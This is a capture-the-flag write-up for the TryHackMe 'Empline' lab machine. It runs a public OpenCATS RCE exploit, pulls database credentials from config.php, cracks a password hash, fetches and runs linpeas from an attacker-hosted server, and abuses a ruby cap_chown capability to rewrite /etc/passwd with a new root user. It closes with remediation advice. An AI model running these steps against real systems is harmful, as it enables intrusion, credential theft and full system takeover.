# Empline — TryHackMe (Medium)

**Techniques:** Subdomain discovery via page source, OpenCATS public RCE
exploit, config file credential leak, hash cracking, Linux capability
abuse (`cap_chown` on ruby) for privesc

## Overview

The main site hides its real application behind a subdomain only visible
in the page source. That subdomain runs OpenCATS 0.9.4, which has a public
RCE exploit. From there, the app's own config file leaks a MySQL password,
which unlocks the user table and a crackable hash for a second account.
Root comes from a Linux capability left on the `ruby` binary, letting it
rewrite `/etc/passwd` directly.

## Recon

```bash
echo "10.112.178.60 empline.thm" | sudo tee -a /etc/hosts
```

```bash
nmap -sC -sV -Pn 10.113.159.107
```

```
22/tcp   ssh     OpenSSH 7.6p1
80/tcp   http    Apache 2.4.29 — "Empline"
3306/tcp mysql   MariaDB 5.5.5-10.1.48
```

## Finding the Real App via Page Source

The main page's source leaks a subdomain not shown anywhere in the UI
itself:

![Subdomain found in page source](images/subdomain-source.png)

```bash
echo "10.112.178.60 job.empline.thm" | sudo tee -a /etc/hosts
```

The subdomain runs OpenCATS 0.9.4, an open-source applicant tracking
system.

## Exploiting OpenCATS: Public RCE

```bash
searchsploit opencats
```

```
OpenCATS 0.9.4 - Remote Code Execution (RCE)  | php/webapps/50585.sh
```

```bash
searchsploit -m php/webapps/50585.sh
```

![Exploit running against the target](images/opencats-exploit.png)

Running it against `job.empline.thm` pops a shell as the web server user.

## Credential Leak via config.php

```bash
ls /var/www/opencats
cat config.php
```

![config.php leaking the MySQL password](images/config-php-password.png)

```
james:[REDACTED]
```

Using these creds against the app's own database:

```bash
mysql -u james -p'[REDACTED]' opencats -e "select user_name,password from user;"
```

```
admin           b67b5ecc5d8902ba59c65596e4c053ec
cats@rootadmin  cantlogin
george          86d0dfda99dbebc424eb4407947356ac
james           e53fbdb31890ff3bc129db0e27c473c9
```

Cracking george's hash offline:

```bash
hashcat -m 0 -a 0 86d0dfda99dbebc424eb4407947356ac /usr/share/wordlists/rockyou.txt --show
```

```
password: [REDACTED]
```

## User Flag

```bash
ssh george@10.113.159.107
cat user.txt
```

```
[REDACTED]
```

## Privilege Escalation: Ruby Capability Abuse

```bash
sudo -l
```

Nothing useful. Pulled down linpeas instead:

```bash
# attacker
python3 -m http.server 5000

# target
wget http://<tun0-ip>:5000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

linpeas flags an unusual Linux capability:

```
/usr/local/bin/ruby = cap_chown+ep
```

`cap_chown` lets the binary change file ownership regardless of normal
permission checks, without needing full root. Ruby can be driven to abuse
this directly:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1002, 1002, "/etc/passwd")'
```

This hands ownership of `/etc/passwd` to the current (unprivileged) user,
making it writable. From there, a new root-equivalent user is appended
with a known password:

```bash
mkpasswd -m sha-512 password123
```

```bash
echo 'toor:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd
su toor
```

```bash
cat /root/root.txt
```

```
[REDACTED]
```

## Fix It

- Don't leak internal subdomains or infrastructure details in page
  source, comments, or client-side code.
- Keep third-party apps like OpenCATS patched. 0.9.4 has multiple public
  RCEs.
- Never store database credentials in a web-accessible config file
  without restricting access to it, and prefer environment variables or a
  secrets manager.
- Weak, crackable passwords made the lateral move to george trivial. Use
  strong, unique credentials per account.
- Audit binary capabilities regularly (`getcap -r / 2>/dev/null`).
  `cap_chown` (or any capability) on a general-purpose interpreter like
  ruby, python, or perl is equivalent to a privilege escalation primitive.
